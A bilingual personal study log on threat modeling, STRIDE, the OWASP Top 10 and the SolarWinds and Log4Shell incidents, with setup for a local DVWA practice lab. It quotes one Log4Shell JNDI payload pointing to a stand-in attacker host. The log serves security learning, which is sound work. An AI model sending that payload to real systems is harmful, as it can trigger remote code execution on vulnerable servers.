# Day 01: Threat Modeling & OWASP Top 10
# 第一天：威脅模型與 OWASP Top 10

**Date:** 2026-06-17  
**Study Time:** ~90 min  
**Status:** 🔄 In Progress

---

## 🎯 Today's Goal / 今日目標

- Understand what threat modeling is and why attackers think differently from defenders
- Read through OWASP Top 10 (2021) — all 10 categories
- Understand 2 real-world case studies: SolarWinds & Log4Shell

理解威脅模型的概念，閱讀完整 OWASP Top 10（2021），研讀兩個真實攻擊事件。

---

## 📖 Concept Notes / 概念筆記

### What is Threat Modeling? / 什麼是威脅模型？

> Threat modeling is the process of identifying potential threats to a system **before** they are exploited.

威脅建模是在攻擊發生**之前**，系統性地找出潛在威脅的過程。

**STRIDE Framework:**

| Letter | Threat | Example |
|--------|--------|---------|
| S | Spoofing | Fake JWT tokens |
| T | Tampering | Modifying API request body |
| R | Repudiation | No audit logs |
| I | Information Disclosure | Stack trace in error response |
| D | Denial of Service | Flooding endpoints |
| E | Elevation of Privilege | IDOR to access other user's data |

---

### OWASP Top 10 (2021) — Quick Reference

| Rank | Category | Key Risk | Relevant to Me |
|------|----------|----------|----------------|
| A01 | Broken Access Control | IDOR, path traversal | API endpoints |
| A02 | Cryptographic Failures | Weak encryption, plaintext secrets | JWT, .env files |
| A03 | Injection | SQLi, XSS, Command Injection | All backends |
| A04 | Insecure Design | Missing rate limit, no threat model | Architecture level |
| A05 | Security Misconfiguration | Default creds, open S3, verbose errors | Docker, K8s |
| A06 | Vulnerable Components | Log4Shell, outdated packages | npm, pip deps |
| A07 | Auth Failures | Weak passwords, broken session | User auth flows |
| A08 | Software & Data Integrity | Supply chain, unsigned packages | CI/CD pipeline |
| A09 | Logging Failures | No logs, insufficient monitoring | agent-assembly audit |
| A10 | SSRF | Fetching internal metadata URLs | LLM tool calls |

> 💡 **Personal Insight:** A09 and A10 are directly applicable to agent-assembly design.
> A09（日誌不足）和 A10（SSRF）直接對應 agent-assembly 的 Tool Use 設計。

---

## 🕵️ Case Study: Real-World Attacks

### 1. SolarWinds Supply Chain Attack (2020)

- **What happened:** Attackers injected malicious code (`SUNBURST`) into SolarWinds Orion software build pipeline
- **Impact:** ~18,000 organizations downloaded the backdoored update, including US government agencies
- **Key lesson:** Even signed, legitimate software can be compromised at the build stage
- **Relates to:** A08 (Software & Data Integrity), CI/CD pipeline security

**攻擊者在建置流程中植入後門，透過合法的軟體更新散布。對應 CI/CD 供應鏈安全。**

### 2. Log4Shell (CVE-2021-44228)

- **What happened:** A JNDI lookup feature in Log4j2 allowed remote code execution via a single log line
- **Payload example:** `${jndi:ldap://attacker.com/exploit}`
- **Impact:** Hundreds of millions of systems exposed; CVSS score 10.0
- **Key lesson:** A widely trusted library can become your biggest vulnerability overnight

**一行 log 觸發 RCE，攻擊面是所有使用 Log4j2 的 Java 應用。對應 A06（易受攻擊的元件）。**

---

## 🛠️ Today's Setup / 今日環境準備

```bash
# Install Burp Suite Community (for Day 02)
# https://portswigger.net/burp/communitydownload

# Start DVWA lab environment
docker run -d -p 8080:80 --name dvwa vulnerables/web-dvwa
# Access at: http://localhost:8080
# Default creds: admin / password

# Verify Nmap installed
nmap --version
```

---

## 💡 Key Takeaways / 今日重點

1. **Attacker mindset**: Always ask "what can go wrong?" before asking "does this work?"
2. OWASP Top 10 is not just a checklist — each item maps to a real class of exploits
3. Supply chain and logging failures (A08, A09) are most relevant to agent-assembly
4. Log4Shell shows that **transitive dependencies** are attack surfaces too

攻擊者思維的核心：**先問「哪裡會出錯」，再問「這功能有沒有用」。**

---

## 📝 Tomorrow / 明日預告

**Day 02:** Burp Suite setup, intercept real HTTP requests, understand request/response cycle from an attacker's view.

---

*Tags: `owasp` `threat-modeling` `web-security` `day01`*
